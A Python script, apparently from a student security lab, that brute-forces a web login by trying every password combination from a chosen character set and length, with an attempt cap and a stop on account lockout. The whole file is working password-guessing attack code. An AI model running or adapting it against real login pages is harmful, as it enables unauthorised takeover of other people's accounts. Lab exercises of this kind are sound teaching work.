#!/usr/bin/env python3
"""
A-02: Online Brute Force Attack - ไล่ลองรหัสผ่านทุกชุดค่าผสมตาม Charset/ความยาวที่กำหนด
ตัวอย่าง (PIN ตัวเลข 4 หลัก 0000-9999):
  python brute_force_attack.py --url http://192.168.1.10/Login1 --user user1 --charset digits --length 4 --max-attempts 200
หมายเหตุ: การโจมตี Online ช้ามากเพราะติด Network Latency (และ Lockout บน Page 3)
ใช้เฉพาะระบบ Lab ของกลุ่มตัวเองเท่านั้น
"""
import argparse
import itertools
import string
import time
from lab_common import new_session, try_login

CHARSETS = {
    "digits": string.digits,
    "lower": string.ascii_lowercase,
    "lowerdigits": string.ascii_lowercase + string.digits,
}


def main() -> None:
    ap = argparse.ArgumentParser(description="Online Brute Force Attack สำหรับ Lab Grp2")
    ap.add_argument("--url", required=True)
    ap.add_argument("--user", required=True)
    ap.add_argument("--charset", choices=list(CHARSETS), default="digits")
    ap.add_argument("--length", type=int, default=4)
    ap.add_argument("--max-attempts", type=int, default=1000, help="จำนวนครั้งสูงสุด (กันการยิงไม่สิ้นสุด)")
    ap.add_argument("--delay", type=float, default=0.0)
    args = ap.parse_args()

    chars = CHARSETS[args.charset]
    total_space = len(chars) ** args.length
    print(f"[*] Target: {args.url} | User: {args.user} | Keyspace: {len(chars)}^{args.length} = {total_space:,} | Max attempts: {args.max_attempts}")

    session = new_session()
    start = time.time()
    attempts = 0
    for combo in itertools.product(chars, repeat=args.length):
        if attempts >= args.max_attempts:
            print(f"[-] STOP: ครบจำนวนครั้งสูงสุด {args.max_attempts} ครั้ง ยังไม่พบรหัสผ่าน")
            break
        password = "".join(combo)
        attempts += 1
        result = try_login(session, args.url, args.user, password)
        if attempts % 50 == 0 or result != "FAILED":
            print(f"[{attempts}] {args.user}:{password} -> {result}")
        if result == "SUCCESS":
            elapsed = time.time() - start
            print(f"[+] CRACKED! username={args.user} password={password} attempts={attempts} time={elapsed:.2f}s rate={attempts / max(elapsed, 0.01):.1f} req/s")
            return
        if result == "LOCKED":
            print(f"[!] Account locked at attempt {attempts} (ระบบป้องกันทำงาน) - หยุดการโจมตี")
            return
        if args.delay:
            time.sleep(args.delay)
    else:
        print("[-] FAILED: ไล่ครบ Keyspace แล้วไม่พบรหัสผ่าน")

    elapsed = time.time() - start
    print(f"[*] Summary: attempts={attempts} time={elapsed:.2f}s rate={attempts / max(elapsed, 0.01):.1f} req/s")


if __name__ == "__main__":
    main()
